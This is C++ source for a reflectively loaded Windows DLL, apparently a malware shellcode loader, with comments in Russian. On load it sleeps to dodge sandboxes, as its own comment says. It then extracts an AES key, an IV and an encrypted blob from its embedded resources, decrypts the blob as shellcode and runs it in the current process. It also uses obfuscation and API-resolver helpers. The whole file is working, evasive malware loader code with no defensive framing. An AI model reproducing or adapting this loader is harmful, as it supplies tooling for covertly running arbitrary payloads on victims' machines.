#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include "ReflectiveLoader.h"
#include "crypto/crypto.h"
#include "execute/execute.h"
#include "api_resolver/resolver.h"
#include "Utils/obfuscate.h"
#include "crt/MyWstring.h"

extern "C" HINSTANCE hAppInstance;

bool ExtractResource(HINSTANCE hInst, int resourceId, unsigned char** outData, DWORD* outSize) {
    HRSRC hResInfo = FindResourceA(hInst, MAKEINTRESOURCE(resourceId), RT_RCDATA);
    if (!hResInfo) return false;

    HGLOBAL hResData = LoadResource(hInst, hResInfo);
    if (!hResData) return false;

    *outSize = SizeofResource(hInst, hResInfo);
    *outData = (unsigned char*)LockResource(hResData);

    return (*outData != nullptr && *outSize > 0);
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD dwReason, LPVOID lpReserved) {
    BOOL bReturnValue = TRUE;
    switch (dwReason) {
        case DLL_QUERY_HMODULE:
            if (lpReserved != NULL)
                *(HMODULE *)lpReserved = hAppInstance;
            break;

        case DLL_PROCESS_ATTACH:
            hAppInstance = hinstDLL;

            // Небольшая пауза для уклонения от песочниц
            Sleep(3000);

            {
                unsigned char *rawKey = nullptr, *rawIv = nullptr, *rawBlob = nullptr;
                DWORD keySize = 0, ivSize = 0, blobSize = 0;

                if (!ExtractResource(hinstDLL, 101, &rawKey, &keySize)) return FALSE;
                if (!ExtractResource(hinstDLL, 102, &rawIv, &ivSize)) return FALSE;
                if (!ExtractResource(hinstDLL, 103, &rawBlob, &blobSize)) return FALSE;

                Vector<BYTE> keyVec((usize)keySize);
                for (DWORD i = 0; i < keySize; ++i) keyVec[i] = rawKey[i];

                Vector<BYTE> ivVec((usize)ivSize);
                for (DWORD i = 0; i < ivSize; ++i) ivVec[i] = rawIv[i];

                Vector<BYTE> blobVec((usize)blobSize);
                for (DWORD i = 0; i < blobSize; ++i) blobVec[i] = rawBlob[i];

                if (keyVec.empty() || ivVec.empty() || blobVec.empty()) return FALSE;

                // Дешифруем AES-CBC (сырой blob из ресурсов)
                Vector<BYTE> decrypt = decryptShellCode(keyVec, ivVec, blobVec);
                if (decrypt.empty()) return FALSE;

                // Выполняем шеллкод локально в текущем процессе
                if (!ExecuteShellCode(decrypt)) return FALSE;
            }
            break;

        case DLL_PROCESS_DETACH:
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
            break;
    }
    return bReturnValue;
}